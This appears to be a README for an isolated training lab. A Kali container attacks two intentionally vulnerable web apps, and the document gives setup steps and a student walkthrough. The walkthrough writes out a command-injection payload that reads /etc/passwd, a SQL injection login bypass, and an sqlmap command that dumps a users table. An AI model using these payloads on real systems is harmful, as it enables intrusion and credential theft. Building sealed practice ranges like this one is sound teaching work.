# Attack Range — a routed, isolated two-network exploitation lab

A Kali attacker on one isolated segment routes, through a **forwarding gateway
pod**, to two deliberately vulnerable web apps on a second isolated segment —
one running as a **VM pod**, one as a **container pod**. The whole range is
sealed from the Internet. A student uses Kali to exploit both targets.

> **Running this on our Proxmox lab server?** See the operator runbook
> [`docs/runbooks/attack-range-on-proxmox.md`](../../docs/runbooks/attack-range-on-proxmox.md)
> — how to reach the deployment, deploy, and run the experiment from the CLI and
> the web UI.

```
  attacker 10.90.0.0/24                 targets 10.91.0.0/24   (both egress-denied)
  ┌───────────────┐    ┌─────────────────────┐    ┌──────────────────────────────┐
  │ kali           │    │ router (forwarding)  │    │ web-cmdi  (VM)      :8080     │
  │ 10.90.0.10     ├────┤ 10.90.0.2 / 10.91.0.2├────┤ 10.91.0.11  cmd injection    │
  │ (container)    │    │ (container)          │    │ web-sqli  (container) :8081   │
  └───────────────┘    └─────────────────────┘    │ 10.91.0.12  SQL injection    │
                                                    └──────────────────────────────┘
```

| Pod | Kind | Vulnerability | Port |
|---|---|---|---|
| `kali` | container | attacker (curl / sqlmap / commix / nmap) | — |
| `router` | container | forwarding gateway between the segments | — |
| `web-cmdi` | **VM** | OS command injection (CWE-78) | 8080 |
| `web-sqli` | container | SQL injection auth bypass (CWE-89) | 8081 |

The two web vulns come from catalog modules (`cmd-injection`, `sqli-login`) in
[crs-app-repo](https://github.com/legiangthanh/crs-app-repo); they are installed
into the target pods at deploy time: the node agent pushes them to the
`crs-podagent` service baked into each image (listening on :8099).

## What this lab exercises

- **Per-pod `forwarding`** — the router pod routes foreign-source traffic between
  two segments (anti-spoof disabled only on that pod).
- **Mixed pod kinds** — a vulnerable **VM** target and a vulnerable **container**
  target side by side, both self-provisioning their module.
- **Content provisioning** — setup and modules pushed by the node agent to the in-guest `crs-podagent` and installed at deploy.
- **Network isolation** — each segment is sealed from the Internet; the router is
  the only inter-segment path.

## Prerequisites

1. An Incus host (KVM for the VM pod; nested virt is fine).
2. The image registry, `crs-imagesvc`, running on the host or the LAN (see
   [`examples/image-registry`](../image-registry/README.md)):
   ```bash
   crs-imagesvc --listen 0.0.0.0:8095 --data-dir /var/lib/crs-imagesvc
   export CRS_IMAGE_REGISTRY=http://127.0.0.1:8095
   ```
3. The four custom images, built once on the Incus host and pushed to the
   registry with [`scripts/bake-images.sh`](scripts/bake-images.sh) (which drives
   [`scripts/bake-podagent-image.sh`](../../scripts/bake-podagent-image.sh)):
   `crs-vuln-deb:latest`, `crs-vuln-vm:latest`, `crs-router:latest`,
   `kali-attacker:latest`. Each runs `crs-podagent` as a systemd service
   (`Restart=always`). The script removes each local Incus copy after the push;
   the node agent downloads the images from the registry into its cache.
   **Upgrading:** destroy any running labs before re-baking or upgrading CRS —
   running pods keep the old podagent and a pod's setup re-runs on every boot.
   Re-pushing `:latest` does not change a running lab, which stays pinned to the
   digests it started with.
   ```bash
   CRS_IMAGE_REGISTRY=http://127.0.0.1:8095 CRS_SRC=/path/to/cyber-range-studio \
     bash scripts/bake-images.sh
   ```
4. A controller started with the registry and the vuln **module repo**:
   ```bash
   sudo crs up --listen 127.0.0.1:8090 --provider incus --data-dir ~/crs-data \
     --image-registry http://127.0.0.1:8095 \
     --module-repo https://github.com/legiangthanh/crs-app-repo
   ```

## Deploy

Static (the committed topology, fixed CIDRs):
```bash
crs run start --file examples/attack-range/lab.yaml --name attack-range --controller http://127.0.0.1:8090
```

Or portable, with CIDRs chosen to avoid the host's real networks:
```bash
CRS_URL=http://127.0.0.1:8090 bash examples/attack-range/scripts/deploy.sh
```

Watch it converge (the VM target takes ~15–30 s longer than the containers to
boot, install its module, and apply its route):
```bash
crs run status attack-range --controller http://127.0.0.1:8090
```

## Student walkthrough

Open the attacker shell:
```bash
incus exec "$(incus list -c n -f csv | grep -- -kali)" -- bash
```

**Recon** (the route to the target network is already set by the lab):
```bash
ip route                              # 10.91.0.0/24 via 10.90.0.2
nmap -sV 10.91.0.11 10.91.0.12
```

**Target 1 — OS command injection (VM), `10.91.0.11:8080`:**
```bash
curl "http://10.91.0.11:8080/?host=127.0.0.1;id"        # -> uid=0(root)
curl "http://10.91.0.11:8080/?host=127.0.0.1;cat%20/etc/passwd"
```
(commix reports "not injectable" here: the parameter is named `host`, which it
confuses with the HTTP `Host` header. Use the manual `curl`.)

**Target 2 — SQL injection auth bypass (container), `10.91.0.12:8081`:**
```bash
curl "http://10.91.0.12:8081/login?user=admin'--&pass=anything"   # -> Welcome, admin!
# sqlmap needs steering (defaults report "not injectable"):
sqlmap -u "http://10.91.0.12:8081/login?user=admin&pass=x" -p user \
  --batch --dbms=sqlite --string=Welcome --technique=U --dump -T users
```

## Notes

- **Setup scripts must be idempotent.** `crs-podagent` re-runs a pod's setup once on every
  guest boot (an agent or `crs up` restart does not), so the routes use `ip route replace` /
  `ip addr replace`, not `add` — otherwise the second run fails with "File
  exists" and the pod is marked failed.
- **Isolation holds** — the targets cannot reach the Internet; the router only
  bridges the two lab segments.
- **Viewing a target's web app in a browser** (optional): a container target can
  be reached with an Incus `proxy` device bound to the host loopback
  (`listen=tcp:127.0.0.1:18081 connect=tcp:127.0.0.1:8081`). A **VM** target
  can't be proxied that way (Incus VM proxies are NAT-only, which the lab's
  isolation drops) — reach it through Kali instead (Kali can route to it).
